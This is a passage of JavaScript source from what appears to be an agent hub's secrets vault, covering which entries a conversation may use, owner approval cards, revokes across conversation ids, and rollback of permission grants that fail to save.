    for (const { row, ref } of agents.values()) if (owns(ref)) ids.add(row.id);
    const ownUnread = [...agents.values()].some((x) => whose(x.ref) === 'unread'), ownNotShown = [...agents.values()].some((x) => whose(x.ref) === 'unshown');
    for (const id of [...ids].sort()) {
      const ref = VI.parseRef(id), row = ref && rowOf(ref);
      if (!row || !classOf(ref, row).runnable) continue;
      const sharedHere = VR.agentScopeOf(ref) && !owns(ref) && held.has(id);   // B-bc3b: another conversation's entry the owner SHARED with this one (its grant row)
      if (VR.agentScopeOf(ref) && !owns(ref) && !sharedHere) continue;   // another conversation's own entry is never listed otherwise (its switch opens nothing to this one)
      const r = VR.refFor(ref.store, ref.entry, ref.field);   // the canonical spelling (the review: encodeURIComponent left !'()* raw)
      const g = d.runnable.has(id) || !scope ? null : grantOf(scope, id);
      const hd = held.get(id);
      const onNow = !refused && d.runnable.has(id);
      const memberPaused = !!(hd && onNow && pressOpened(d, id) && !memberUsable(d, id, hd.grant));   // round 7 (MAJOR item 2, invariant iii): the entry is ON by another conversation's PRESS and THIS member was never resumed — the list reads the SAME `opened` fact the judge does, so it can never say «yours to use» while the door refuses it
      const paused = sharedHere ? refused : memberPaused || (!onNow && !g && (refused || !!(d.suspended && d.suspended.has(id)) || !!hd));   // B-bc3b: a shared agent entry has no switch — only a refused store pauses it   // round 3 (A6): say PAUSED for a turned-OFF entry; round 4 (A7 + item 4): a standing grant is PAUSED until the switch is ON (never «yours to use» without it)
      const pv = (owns(ref) && row.provenance) || {};
      const ew = wordsOfRow(row);   // lane vault-entry-description: its name and description (another agent's or the owner's words — belted)
      // row B-0b6d — THE USE LAW's ONE MORE NAMED EXCEPTION (the owner 2026-12-01: «用户名允许直接读»): a USER NAME this caller may use NOW
      // (its own, a grant, a standing member, ON) is answered beside its name; any other kind never (scripts/test-vault-law ⑨ names this one)
      // THE READ IS NEVER LOOSER THAN THE USE (主开发 r7504 (4) — the owner's «a GRANTED entry»): answered where a use by this asker needs
      // no card — its own, a grant (whatever the switch), a standing member — never on the switch alone (a use there may still ask);
      // a store THIS kind lives in only (the hub's own secrets); a value that cannot be read answers no value, never the whole list
      const gRead = scope ? grantOf(scope, id) : null;
      let nameNow = null;
      if (ref.store === 'secrets' && row.kind === VK.USER_NAME_KIND && !paused && (owns(ref) || !!gRead || !!hd)) { try { nameNow = valueOf(ref); } catch { nameNow = null; } }
      out.push({ ref: r ? r.ref : null, store: ref.store, label: ew.name, ...(ew.note ? { note: ew.note } : {}), kind: row.kind, field: ref.field, ...(typeof nameNow === 'string' ? { value: nameNow } : {}), ...(row.file && row.file.derived && !paused && (owns(ref) || !!g || !!hd || onNow) ? { derived: row.file.derived } : {}), ...(paused ? { paused: true } : {}), ...(owns(ref) ? { by: 'own', ...(pv.prov === 'minted' ? { minted: true, for: VR.forHostOf(pv.forHost) } : {}) } : g ? { by: 'grant', once: g.once, until: new Date(g.until).toISOString() } : hd ? { by: 'standing', grant: hd.grant, hosts: hd.hosts, commands: (hd.commands || []).map((c) => VUG.commandWords(c)), scopes: scopesWordsOf(hd.scopes), source: hd.source || null, ...(hd.at ? { since: new Date(hd.at).toISOString() } : {}), paused, ...(hd.until ? { until: new Date(hd.until).toISOString() } : {}) } : {}) });   // lane vault-standing-request: the scope (hosts / commands), who wrote it, since when   // derived: B-0830 U3a (主开发 r5838 (3)) — a key file's or a certificate's PUBLIC facts, read by a caller ONLY for an entry it may use now (its own, its grant, a standing share, the run switch on — never paused): the grant is the boundary; any other row reads as before
    }
    let standingUnread = null; try { standingUnread = useGrants && typeof useGrants.marksUnread === 'function' ? useGrants.marksUnread() : null; } catch { standingUnread = null; }   // r3104 (a): the standing approvals' marks held — said, never «none held»
    const undecidedNow = undecidedOf(caller);   // r3205 (2): an UNDECIDED row naming this conversation — said, never «none held»
    return { ok: true, entries: out.filter((x) => x.ref), ...(ownUnread ? { ownUnread: OWN_UNREAD_WORDS } : {}), ...(ownNotShown ? { ownNotShown: OWN_NOT_SHOWN_WORDS } : {}), ...(standingUnread ? { standingUnread } : {}), ...(undecidedNow.length ? { standingUndecided: { entries: undecidedNow, words: UNDECIDED_WORDS } } : {}) };
  }

  // ── THE CARD (exit-proxy's ask: one per conversation × shape, 60 s, the item and the ask ONE state) ──
  const pairOf = (conv, key) => `${conv}\n${key}`;
  /** r4: a held member's LIVE scopes as the CLI says them — each with its own end (`vibespace-vault list` / `uses`). */
  const scopesWordsOf = (list) => (Array.isArray(list) ? list : []).map((s) => ({ kind: s.kind, scope: s.kind === 'host' ? s.host : s.kind === 'window' ? 'any run (the 1-hour approval)' : VUG.commandWords(s.command), until: Number(s.until) > 0 ? new Date(Number(s.until)).toISOString() : null }));
  /** `fact` (lane wake-approve-card r3): the PERSON's mark — the answer came through THE person verdict (src/routes/vault.js
   *  `person`), so the item's record says «allowed by you · 09:41» (resolvedFact {decidedBy: 'person', decidedAt}). */
  // B-ae8c unit 4 (主开发 r12447): a card's or a request's JOURNAL word — the conversation by its own id, else its key; the card keeps `who`
  const convWord = (r) => String((r && (r.conv || r.sessionKey)) || 'a conversation');
  /** ROW B-0b2c: WHO ASKED, AS IT RUNS WHEN THE OWNER ANSWERS → does it run? A request stands until it is answered or the vault locks, a late run card for a day. A resume may give the conversation another id
   *  meanwhile, and the earlier id, opened again, is another conversation: «one runs that has that id» gave ITS answer to whoever had the id by then. The window it was asked from, running and showing that id, is
   *  the asker. Else it is who that conversation is called NOW, by when it asked (src/server/stored-by.js doersNow), in the window that shows it, and the record goes on under both: the answer, the quiet minutes
   *  and the bound read them there. It runs nowhere, or nobody can say who it was: the card closes «conversation gone», nothing is given, and the agent may ask again. All of `qs` in one ask of the list */
  function askersRun(qs) {
    if (typeof windows !== 'function') return qs.map((q) => !!liveOf(q.conv));
    let all = []; try { all = (windows() || []).filter(Boolean); } catch { all = []; }
    const runs = qs.map((q) => {
      const w = all.find((x) => x.scope === q.scope), fork = /^webui:/.test(q.conv || '');
      if (fork && w && w.conv) goesOn(q, w.conv, q.scope, w.program);   // it has its own id by now
      return !q.conv ? false : fork ? !!w : w && w.conv === q.conv ? true : null;
    });
    const rest = qs.filter((_q, i) => runs[i] === null), said = rest.length ? SB.doersNow(namesNow, rest.map((q) => ({ id: q.conv, at: q.namedAt || q.askedAt }))) : [];
    rest.forEach((q, i) => {
      const id = said[i].id, at = id ? all.find((w) => w.conv === id) : null;
      if (at || (id && (id !== q.conv || all.some((w) => w.scope === q.scope)))) goesOn(q, id, at ? String(at.scope) : `gone:${id}`);   // (closed, gone on or its window shows another one by now: its card holds nobody else's ask)
      runs[qs.indexOf(q)] = !!at;
    });
    return runs;
  }
  const askerRuns = (q) => askersRun([q])[0];
  /** THE OWNER'S REVOKES AS THEY STAND NOW. One of a fork that had no id yet stands under its window's name: it goes on under the conversation's own id as soon as a look here finds that window with one, and is written down so. `away` = that
   *  window is closed, or shows another conversation by now, and no look came between: whose it was nobody can say */
  function revokesNow(was = null) {
    const cur = load(), d = cur && !cur.held ? cur : was;   // (what stands now: the asker's copy may be older than a Revoke pressed while its run waited)
    const ofWindow = (x) => (/^webui:/.test(x.conv) ? x.conv.slice(6) : null);
    if (typeof windows !== 'function' || !d || !(d.policyRevoked || []).some(ofWindow)) return (d && d.policyRevoked) || [];
    let all = []; try { all = (windows() || []).filter(Boolean); } catch { all = []; }
    let named = false;
    const rows = d.policyRevoked.map((x) => { const s = ofWindow(x), w = s && all.find((y) => String(y.scope) === s); if (w && w.conv) { named = true; return { conv: String(w.conv), key: x.key, from: now(), at: now() }; } return s && !w ? { ...x, away: true } : x; });
    if (named) save({ runnable: d.runnable, always: d.always, policyRevoked: rows.map(({ away, ...x }) => x) });   // (a store that is held keeps the window's name: the next look writes it)
    return rows;
  }
  /** THE OWNER'S REVOKE IS FOR THE CONVERSATION: under whatever id it goes by now, asked by both its times (the first approval it takes back, and the owner's act), and under its window's name, which a fork goes by until it has an id. The
   *  earlier id keeps it as well; where nobody can say who that was, it holds (a card is drawn) */
  const revokedFor = (d, caller, key) => {
    const rows = revokesNow(d).filter((x) => x.key === key), mine = [caller.conversationId, `webui:${scopeOf(caller)}`]; if (rows.some((x) => x.away || mine.includes(x.conv))) return true;
    const of = rows.filter((x) => !/^webui:/.test(x.conv)).flatMap((x) => [...new Set([Number(x.from) || 0, Number(x.at) || 0])].map((at) => ({ id: x.conv, at })));
    return SB.doersNow(namesNow, of).some((w) => w.unread || w.lost || (w.may || [w.id]).includes(caller.conversationId));
  };
  /** WHAT THIS DOOR WAS TOLD OF A CONVERSATION BY ITS ID (an «always», a command it was allowed once, the pass of a late «allow once») IS OF THE ONE THAT WAS CALLED SO THEN (row B-0b2c). That id, opened again after a resume gave the
   *  conversation another one, is asked anew; so is the one that went on, as before. Not known just now, or not shown: a card. (A fork's stands under its window's name, and is no other's) */
  const toldOf = (caller, at) => /^webui:/.test(caller.conversationId) || SB.doersNow(namesNow, [{ id: caller.conversationId, at }])[0].id === caller.conversationId;
  /** THE CALLER BY A NAME OF ITS OWN, at each of this door's four entries. A fork that waits for its first message (`conv` null) shows its parent's id: here it goes by its window (`webui:`, as a grant names one), for all that is
   *  kept by a conversation: its cards, the rights it is given and those it has, a late card found again, what it counts against. Else its parent has them, and it has its parent's. `forkOf` = that parent, for a list that leaves it out */
  const itself = (caller) => (caller && caller.conv === null && caller.scope && caller.conversationId ? { ...caller, conversationId: `webui:${caller.scope}`, sessionKey: `webui:${caller.scope}`, forkOf: caller.conversationId } : caller);
  /** …the record under the id and the window it has now: a request's pair is its window's, a run card's its conversation's. `namedAt` = from when on it goes by that id */
  function goesOn(q, conv, scope, program = 'claude') {   // `program` = for one that went by its window: the agent program of that window
    const was = q.pair, to = !was ? was : q.ref ? pairOf(scope, q.id) + was.slice(pairOf(q.scope, q.id).length) : pairOf(conv, q.key);
    for (const m of [reqByPair, byPair, latePair]) if (was && m.get(was) === q.askId) { m.delete(was); if (!m.has(to)) m.set(to, q.askId); }
    if (q.quietPair) q.quietPair = pairOf(scope, q.id);
    const its = q.sessionKey ? String(q.sessionKey).replace(/^([a-z][a-z0-9_-]*):.+$/, (_k, was0) => `${was0 === 'webui' ? program : was0}:${conv}`) : q.sessionKey, shape = (k) => `${k || 'vault'}\n${q.shapeId}`;
    if (q.shapeId && lateByShape.get(shape(q.sessionKey)) === q.askId) { lateByShape.delete(shape(q.sessionKey)); if (!lateByShape.has(shape(its))) lateByShape.set(shape(its), q.askId); }   // a late card, found by its conversation's key too
    if (/^webui:/.test(q.sessionKey || '') && its !== q.sessionKey && userTodos && typeof userTodos.rekey === 'function') try { userTodos.rekey(q.sessionKey, its); } catch (e) { log(`${convWord(q)}: its cards in For you stay under its window's name: ${(e && (e.code || e.name)) || 'Error'}`); }   // (as at its next word of its state: agent-routes/status.js)
    Object.assign(q, { pair: to, conv, scope, sessionKey: its, namedAt: now() });
  }
  function letGo(q, outcome) {
    if (!asks.has(q.askId)) return false;
    asks.delete(q.askId);
    if (byPair.get(q.pair) === q.askId) byPair.delete(q.pair);
    settled.set(q.askId, outcome === 'expired' ? 'expired' : 'settled');
    while (settled.size > SETTLED_MAX) settled.delete(settled.keys().next().value);
    try { timers.clear(q.timer); } catch { }
    return true;
  }
  /** …and the card's record alone, behind a landing (B-574d): its item ends as `by`, with the fact that ended it. One that is no longer open stays as it is */
  function endItem(todoId, by, fact = null) {
    if (!todoId || !userTodos) return;
    try { const it = userTodos.get?.(todoId); if (it && it.status === 'open') { if (fact && typeof userTodos.resolveAnswered === 'function') userTodos.resolveAnswered([todoId], by, fact); else userTodos.setStatus(todoId, 'done', by); } } catch (e) { notEnded(todoId, by, e); }
  }
  /** a card that For you did not let end stays there: the journal names it */
  const notEnded = (todoId, by, e) => log(`the card ${todoId} could not end as ${by} (${(e && e.code) || 'refused'}): it stays in For you`);
  function settle(q, outcome, why = outcome, fact = null) {
    if (!letGo(q, outcome)) return false;
    if (q.todoId && userTodos) { try { const it = userTodos.get?.(q.todoId); const by = outcome === 'expired' ? 'ask-expired' : why === 'gone' ? 'ask-over' : outcome === 'changed' ? 'ask-changed' : outcome; if (it && it.status === 'open') { if (fact && typeof userTodos.resolveAnswered === 'function') userTodos.resolveAnswered([q.todoId], by, fact); else userTodos.setStatus(q.todoId, 'done', by); } } catch (e) { notEnded(q.todoId, outcome, e); } }
    log(`${convWord(q)}: the run card for \`${q.head}\` ${outcome === 'expired' ? 'got no answer in 60 s' : outcome}`);
    try { q.resolve({ outcome, askId: q.askId, ...(fact && fact.windowFor ? { window: true } : {}) }); } catch { }   // r7: an «Allow for 1 hour» press (its record is an «always» one, `windowFor`)
    return true;
  }
  /** A STANDING GRANT WRITTEN BY AN OWNER'S PRESS (the run card's «Always» — its hosts or, lane vault-standing-request, its
   *  command shape — and the Allow of an agent's standing request): ONE vault-use member per entry (`principal` × `grant` =
   *  { hosts?, commands?, until, tool?, source }) through the ONE writer, the entry's switch flipped in the SAME act
   *  (`keepPaused`: a PRESS opens it — only this member is resumed, the grants the owner paused stay paused). ALL-OR-NOTHING
   *  (round 7/9 item 3): every entry is judged FIRST (exists, runnable), every row and switch SNAPSHOT before the first write,
   *  and a write that fails partway RESTORES the snapshot (rows through the raw writer — a narrowing that never resumes —,
   *  switches + press markers, the restore PUSHED to open Vault windows as the flip was).
   *  → { ok: true, grants } | { ok: false, judged: <named refusal>, why } (an entry gone / with its own door — nothing written)
   *  | { ok: false, code } (a write failed — everything restored).
   *  B-574d (主开发 r17816): the rows are handed to the disk and the switch is on it at once. Where the rows are on their way the answer has `landed`, a promise of what became of them: 'kept' | 'lost' (the
   *  grants store took them back, and the switch goes back here) | 'closed' (`still()` said no by then: the card was closed by somebody else, so both are taken back). What the cap switched off is told once they are kept.
   *  `claim`: what this press gives, as a card's record names it (saysNow reads the rows by it) · `stays()`: every entry of it is switched on yet, by the toggle this press found or made.
   *  The switches are on their way to their own file (r18248), and the press waits for both. Where the disk refuses that one, its rows go back too, where they landed: 'lost', as for rows that were refused (主开发 r17957) */
  function standOpen(ids, principal, grant, by, still = () => true) {
    for (const id of ids) { const ref = VI.parseRef(id), row = ref && rowOf(ref), c = ref && classOf(ref, row); if (!row || !c || !c.runnable) return { ok: false, why: 'entry_unknown', judged: c && !c.runnable ? named('entry_has_its_own_door', { door: c.door }) : named('entry_unknown') }; }
    const o = ownerLoad(); if (o.held) return o.held;   // 主开发 r3147 (1): THE ONE DOOR — the press's own load may SET the hold (torn bytes met again after a lift): loaded, THEN asked, before any snapshot or write
    { const m = marksHeldOf(); if (m) return m; }   // 主开发 r3255: the grants' marks held ⇒ refused by name beside the one door, before any snapshot or write (addMember would refuse AFTER this store's switch was written)
    const d0 = o.d;
    const prior = { runnable: new Set(d0.runnable), suspended: new Set(d0.suspended), opened: d0.opened || {}, touched: { ...(d0.touched || {}) } };   // B-be21: the toggle stamps too
    // r4 (C — the acceptance P4: the restore went through setRow, judged against the row the partial write had left, so a
    // replaced legacy wildcard could not be put back and its {ok:false} was never read — a REFUSED press left a no-end grant
    // written): each entry's row AS IT IS (useGrants.snapshotRow — its verified members, its exceptions), put back RAW on a
    // partial failure (restoreRow: no row rules — it restores what WAS); every restore's answer read, one that fails stops the
    // press BY NAME (`restore_failed`), never a silent half-write
    const rowSnap = new Map();
    for (const id of ids) { let s = null; try { s = useGrants.snapshotRow(id); } catch { s = null; } if (!s || !s.ok) return { ok: false, code: (s && s.code) || 'failed' }; rowSnap.set(id, s); }
    const claim = claimOf(ids, GM.principalKey(GM.bareOf(principal)), grant), note = noteOf(ids, claim, prior, by); if (note) { pressing.set(note.id, note); d0.pressing = [...(d0.pressing || []), note]; }   // B-574d: in the file with the first thing it changes there
    const touched = [], made = [], changes = [], rowed = [], own = []; let failCode = null;   // (`rowed`: whose row this press wrote or tried to; what the cap dropped is in the press's note, told only if the press holds: B-be21; `own`: what it changed in this store)
    pressActs = own; let writes; try { writes = GS.answering(useGrants, () => { for (const id of ids) {
      touched.push(id);
      // r5 (the r4 acceptance's press probe C3: a write that THREW — not {ok:false} — left E1 written, no restore, no line): a throw
      // anywhere in an entry's write is a failed write like any, restored below by the same road
      try {
        const sr = setRunnable({ id, on: true, reauthed: true, by: String(by).slice(0, 40), keepPaused: true, quietEvict: true, stamped: (at, off) => { if (!note) return; const e = note.entries.find((x) => x.id === id); if (e) e.stamp = at; note.evicted.push(...off.map((k) => ({ id: k, touched: prior.touched[k], opened: prior.opened[k] || null }))); } });
        if (!sr.ok) { failCode = sr.code; break; }
        rowed.push(id);
        const w = useGrants.addMember(id, principal, grant, { by: String(by).slice(0, 40) });
        if (!w.ok) { failCode = w.code; break; }
        made.push(w.grant); changes.push({ id, ...(w.changes || {}) });
        const rm = resumeMember(id, w.grant);   // round 7 (MAJOR item 2): resume ONLY this member — the owner's OTHER paused grants on this entry stay paused
        if (!rm.ok) { failCode = rm.code; break; }   // (a member that stays paused is not «always allowed»)
      } catch (e) { failCode = 'not_written'; log(`[vault-run] a press's write for ${id} threw (${String(e && e.message || e).slice(0, 160)}) — what it wrote is put back`); break; }
    } }); } finally { pressActs = null; }
    if (failCode) noteGone(note && note.id);
    if (failCode === 'store_held' && touched.length === 1 && !made.length) return named('store_held', { why: storeHeld ? storeHeld.why : 'held' });   // 主开发 r3147 (2) / r3267 (2): the ONE early return — nothing was written, nothing to put back   // 主开发 r3147 (2): nothing was written — nothing to put back
    if (failCode) {
      const failed = [];
      for (const id of rowed) { let r = null; try { r = GS.unasked(() => useGrants.restoreRow(id, rowSnap.get(id), { by: String(by).slice(0, 40) })); } catch (e) { r = { ok: false, code: 'not_written', error: e.message }; } if (!r || !r.ok) failed.push({ entry: id, code: (r && r.code) || 'not_written' }); }   // every row back to what it WAS, raw (never resumes a member)
      const sw = load() === d0 ? { ok: true } : switchesBack({ runnable: prior.runnable, suspended: prior.suspended, opened: prior.opened, touched: prior.touched });   // every switch + every press marker back to its prior state (none of its writes went through: there is nothing to put back). B-be21: the stamps back too (an evicted entry put back keeps its place in the order); no eviction notice was filed
      if (!sw.ok) failed.push({ entry: 'switches', code: sw.code || 'not_written' });
      try { vault.contentsChanged && vault.contentsChanged('switch'); } catch { }   // PUSH the restore like the flip was pushed — open Vault windows show the switch as it is on disk
      if (failed.length) { log(`[vault-run] a press failed (${failCode}) and ${failed.length} of what it wrote could not be put back: ${failed.map((f) => `${f.entry}: ${f.code}`).join(', ')}`); audit('vault-restore-failed', { by: String(by).slice(0, 40), cause: failCode, failed }); return { ok: false, code: 'restore_failed', cause: failCode, failed }; }
      return { ok: false, code: failCode };
    }
    const stamps = new Map(ids.map((id) => [id, ((load() || {}).touched || {})[id]])), stays = () => { const d = load(); return !!d && !d.refused && ids.every((id) => d.runnable.has(id) && (d.touched || {})[id] === stamps.get(id)); };
    const press = { note, flips: flippedBy(ids, prior, note) }, revs = new Map(ids.map((id) => [id, revOf(id)])), mine = { ids, pk: claim.principal, taken: new Set() };
    if (writes.none) { pressKept(press); return { ok: true, grants: made, changes, claim }; }
    onWay.add(mine);
    const landed = writes.landed().then((r) => {
      const open = still(); onWay.delete(mine);
      if (r.ok && open && !mine.taken.size) { pressKept(press); return 'kept'; }
      const goesBack = () => {
        const there = (id) => r.ok || (own.some((a) => a.back) && (revOf(id) === revs.get(id) || landedAs({ ...claim, entries: [id] }) === true)), back = ids.filter((id) => !mine.taken.has(id) && there(id));   // (rows that landed while the switches did not)
        if (back.length) rowsBack(back, rowSnap, revs, claim.principal, by);
        pressBack(press);
      };
      if (r.ok) goesBack(); else GS.unasked(goesBack);   // (refused: what goes back is written by itself, and the answer of the press does not wait for it)
      return r.ok && !open ? 'closed' : 'lost';
    });
    return { ok: true, grants: made, changes, claim, stays, landed };
  }
  /** THE ONE WAY BACK of what a press changed in this store (主开发 r17996), in the press itself and behind its landing: in memory at once, whatever the disk says of it, for a switch or a marker left there makes a right usable that its owner
   *  had closed. The file has the press's note till the next write of it lands → { ok: true } | the refusal, where every entry is closed already (a store that is held or refused, a locked vault) */
  function switchesBack(next) {
    const d = load(); if (!d || d.refused) return heldNow() || { ok: false, code: d ? 'not_written' : 'vault_locked' };
    return save({ always: d.always, ...next }, { back: true });
  }
  // ── A PRESS WHOSE ROWS DID NOT REACH THE DISK (B-574d, 主开发 r17816) ──
  // `pressing`: the notes of this life's presses, in the switches' own file from the first thing a press changes there till its rows are on the disk; a hub that ends in between is followed by one that judges them (pressesOfBefore)
  // `flips`: each entry that a press switched on while its rows are on their way → { was: { off, opened, touched } as before it, stamp: its own toggle's, by: the presses that wait on it }. The first one that lands keeps it on; when none
  // did, the last of them puts it back, only where nobody has touched it since and nobody else was let in. `owed`: what the end of a press does, where it came while the vault was locked: run at the next unlock
  const flips = new Map(), owed = [], pressing = new Map(), onWay = new Set(), revOf = (id) => { try { return useGrants.publicFor(id).rev || null; } catch { return null; } };
  const notesNow = () => [...pressing.values(), ...((db && db.pressing) || []).filter((x) => !pressing.has(x.id))], waitsOn = (gid, but = null) => notesNow().some((x) => x.id !== but && x.entries.some((e) => e.gid === gid && !e.had));
  const claimOf = (ids, pk, g) => { let scopeCmd = null; if (g.commands) try { const c = GM.commandListOf(g.commands); scopeCmd = c && c[0] ? GM.commandKeyOf(c[0]) : null; } catch { scopeCmd = null; } return { principal: pk, entries: ids.slice(), until: g.window || g.until || null, ...(g.window ? { windowFor: '1h' } : { ...(g.commands ? { scopeCmd } : {}), ...(!g.commands || (g.hosts || []).length ? { scopeHosts: (GM.hostListOf(g.hosts) || g.hosts || []).slice() } : {}) }) }; };   // (a standing request may name both)
  /** what a press changes in this store, before it does. A press that comes while another one's rows are on their way stands on what that one changed: the switch is that one's to put back and its own (`flip`), and a marker that no
   *  landed press has put there is not `had` */
  function noteOf(ids, claim, prior, by) {
    const entries = ids.map((id) => { const gid = VUG.grantIdOf(id, claim.principal), stamp = prior.touched[id], f = flips.get(id); return { id, gid, had: !!(((prior.opened[id] || {}).resumed || {})[gid]) && !waitsOn(gid), stamp, flip: !prior.runnable.has(id) ? { off: prior.suspended.has(id), opened: prior.opened[id] || null, touched: stamp } : f && f.stamp === stamp ? f.was : null }; });
    if (!entries.some((e) => e.flip || (prior.opened[e.id] && !e.had))) return null;   // (no switch and no marker moves: nothing here to put back)
    return { id: `pr-${crypto.randomBytes(6).toString('hex')}`, by: String(by).slice(0, 40), claim, entries, evicted: [] };
  }
  /** a press is over: its note leaves the store in memory, and the file with the next write of it → was there one? */
  function noteGone(id) { if (!id) return false; pressing.delete(id); const had = !!db && (db.pressing || []).some((x) => x.id === id); if (had) db.pressing = db.pressing.filter((x) => x.id !== id); return had; }
  /** its rows are on the disk: the switch stays, and so does its marker whatever becomes of an earlier press of that conversation; the owner is told what the cap turned off for it, and the note goes. Locked by then: at the next unlock, and
   *  not by the rows, for by then somebody may have written others */
  function pressKept(press) {
    const n = press.note, d = load(); if (!d) { owed.push(() => pressKept(press)); return; }
    for (const [id, f] of press.flips) if (flips.get(id) === f) flips.delete(id);
    if (!n || d.refused) { noteGone(n && n.id); return; }
    const off = n.evicted.map((e) => e.id).filter((k) => !d.runnable.has(k)); if (off.length) noteEvicted(off);
    const wasIn = noteGone(n.id), mine = new Set(n.entries.map((e) => e.gid)); for (const x of notesNow()) for (const e of x.entries) if (mine.has(e.gid)) e.had = true;
    if (wasIn) { const w = save({ runnable: d.runnable, always: d.always }); if (!w.ok) log(`[vault-run] the note of a press whose permission is saved could not leave data/${STORE_FILE} (${w.code}): the next write of it leaves it out`); }
  }
  /** THE PRESSES OF A HUB THAT ENDED BEFORE THEIR ROWS WERE ON THE DISK, judged as the file is read, before any run is (judgeNotes): by the rows this hub has (landedAs). There: only the note goes. Not there: the switch and the marker go
   *  back by the press's own way, for a marker left behind would make an older grant of that conversation usable that the owner had paused → is there one whose rows cannot be read (it stays, and is asked again at the next look)? */
  function pressesOfBefore() {
    const before = db.pressing.filter((r) => !pressing.has(r.id)), claims = before.map((r) => r.claim), list = before.map((r, i) => [pressFrom(r), landedAs(r.claim, claims.slice(i + 1)), r.entries.length]);   // (as they were pressed)
    for (const kept of [true, false]) for (const [press, is, n] of list) if (is === kept) { if (kept) pressKept(press); else { log(`[vault-run] a standing permission of before this start did not reach the disk: the switch of ${n} entr${n === 1 ? 'y goes' : 'ies goes'} back`); pressBack(press); } }
    return list.some(([, is]) => is === null);
  }
  /** the press of a note that this start has read: every note of one switch waits on the one going back of it */
  function pressFrom(r) {
    const mine = new Map();
    for (const e of r.entries) { let f = flips.get(e.id); if (e.flip && !(f && f.stamp === e.stamp)) flips.set(e.id, f = { was: e.flip, stamp: e.stamp, by: new Set() }); if (f && f.stamp === e.stamp) { f.by.add(r.id); mine.set(e.id, f); } }
    return { note: r, flips: mine };
  }
  function flippedBy(ids, prior, note) {
    const d = load() || {}, mine = new Map();
    for (const id of ids) {
      const stamp = (d.touched || {})[id];
      if (!prior.runnable.has(id) && d.runnable && d.runnable.has(id)) flips.set(id, { was: { off: prior.suspended.has(id), opened: prior.opened[id] || null, touched: prior.touched[id] }, stamp, by: new Set() });
      const f = flips.get(id);
      if (note && f && f.stamp === stamp) { f.by.add(note.id); mine.set(id, f); }
    }
    return mine;
  }
  function pressBack(press) {
    const n = press.note, d = load(); if (!n) return;
    if (!d) { owed.push(() => pressBack(press)); return; }
    noteGone(n.id); if (d.refused) return;   // (every entry is closed already, till the owner writes that store anew)
    const runnable = new Set(d.runnable), suspended = new Set(d.suspended), opened = { ...(d.opened || {}) }, touched = { ...(d.touched || {}) };
    for (const { id, gid, had } of n.entries) {
      const f = press.flips.get(id), op = opened[id];
      if (f) f.by.delete(n.id);
      if (op && op.resumed && op.resumed[gid] && !had && !waitsOn(gid)) { const { [gid]: _mine, ...resumed } = op.resumed; opened[id] = { ...op, resumed }; }
      if (!f || f.by.size || flips.get(id) !== f) continue;
      flips.delete(id);
      if (touched[id] !== f.stamp || !opened[id] || Object.keys(opened[id].resumed || {}).length) continue;
      runnable.delete(id); if (f.was.off) suspended.add(id);
      if (f.was.opened) opened[id] = f.was.opened; else delete opened[id];
      if (f.was.touched == null) delete touched[id]; else touched[id] = f.was.touched;
    }
    for (const { id: k, touched: at, opened: op } of n.evicted) if (!runnable.has(k) && !suspended.has(k) && rowOf(VI.parseRef(k))) { runnable.add(k); touched[k] = at; if (op) opened[k] = op; }
    switchesBack({ runnable, suspended, opened, touched });
    { const dd = load(), off = n.evicted.map((e) => e.id).filter((k) => !(dd && dd.runnable.has(k))); if (off.length) noteEvicted(off); }   // (where the entry stays on for somebody else there is no room for them)
    try { vault.contentsChanged && vault.contentsChanged('switch'); } catch { }
  }
  if (typeof vault.onUnlock === 'function') vault.onUnlock(() => GS.unasked(() => { for (const end of owed.splice(0)) end(); }));   // (they are the ends of presses made before: the unlock's own answer waits for none of them)
  /** …and the rows, where they did land and the card was closed meanwhile: as they were, or, where somebody wrote one since, without what this conversation has there. Another press of it that is on its way there (`onWay`) goes with
   *  that, and hears that it was not kept; a card of before that gave a right there says that it was taken back (takeBack). Locked by then: at the next unlock */
  function rowsBack(ids, snaps, revs, pk, by) {
    if (vaultState() !== 'unlocked') { owed.push(() => rowsBack(ids, snaps, revs, pk, by)); return; }
    const failed = [];
    for (const id of ids) { let r = null; try { r = WHO.as(WHO.hub('rolled-back'), () => (revs.get(id) != null && revOf(id) === revs.get(id) ? useGrants.restoreRow(id, snaps.get(id), { by: String(by).slice(0, 40) }) : (onWay.forEach((o) => { if (o.pk === pk && o.ids.includes(id)) o.taken.add(id); }), takeBack({ id, principal: pk, by: String(by).slice(0, 40) })))); } catch { r = null; } if (!r || !r.ok) failed.push({ entry: id, code: (r && r.code) || 'not_written' }); }
    if (failed.length) backFailed('card_closed', failed, by);
  }
  function backFailed(cause, failed, by) { log(`[vault-run] ${failed.length} of what a press wrote could not be put back (${cause}): ${failed.map((f) => `${f.entry}: ${f.code}`).join(', ')}`); audit('vault-restore-failed', { by: String(by).slice(0, 40), cause, failed }); }
  /** THE CARD WHILE ITS RIGHT IS ON ITS WAY: open, with no answer to press, saying that it is being saved (`action.saving`: how it ends if that lands, so a start can end it by the row it finds). `null`: it can be answered again */
  function savingOn(q, type, saving) {
    if (!q.todoId || !userTodos || typeof userTodos.reshapeItems !== 'function') return;
    try { userTodos.reshapeItems((it) => { if (it.id !== q.todoId || it.status !== 'open' || !it.action || it.action.type !== type || it.action.askId !== q.askId) return false; const { saving: _was, ...act } = it.action; it.action = saving ? { ...act, saving: { ...saving, at: now() } } : act; if (saving) it.expiresAt = null; return true; }); } catch (e) { log(`${convWord(q)}: its card could not say that the answer is being saved (${(e && (e.code || e.name)) || 'Error'})`); }
  }
  /** what the rows say NOW of what a press gave (rowSays; the hour's by its own window) → 'held' | 'replaced' | 'gone' | 'memory' */
  function saysNow(f) {
    if (!f.windowFor) return rowSays(f);
    try { return f.entries.every((e) => { const p = useGrants.publicFor(String(e)); if (!p || p.unknown) return true; const m = (p.to || []).find((x) => x && x.principal === f.principal); return !!m && (m.scopes || []).some((s) => s.kind === 'window' && Number(s.until) === Number(f.until)); }) ? 'held' : 'gone'; } catch { return 'held'; }
  }
  /** DO THE ROWS HOLD WHAT A PRESS GAVE, asked at a start of a press that the hub before it did not see land: each of its scopes with the very end it gave, or with the end of a press that came after it and wrote over it (`later`:
   *  of those a start asks of). An older scope with no end, or with a later one, admits its runs too, and is not this press: by rowSays it would pass for it → true | false | null (a row that cannot be read says nothing) */
  function landedAs(f, later = []) {
    if (!useGrants || typeof useGrants.publicFor !== 'function' || !f || typeof f.principal !== 'string' || !Array.isArray(f.entries)) return false;
    const endAt = (x) => (x.until == null ? null : Number(x.until)), want = scopesOf(f); if (!want.length) return false;
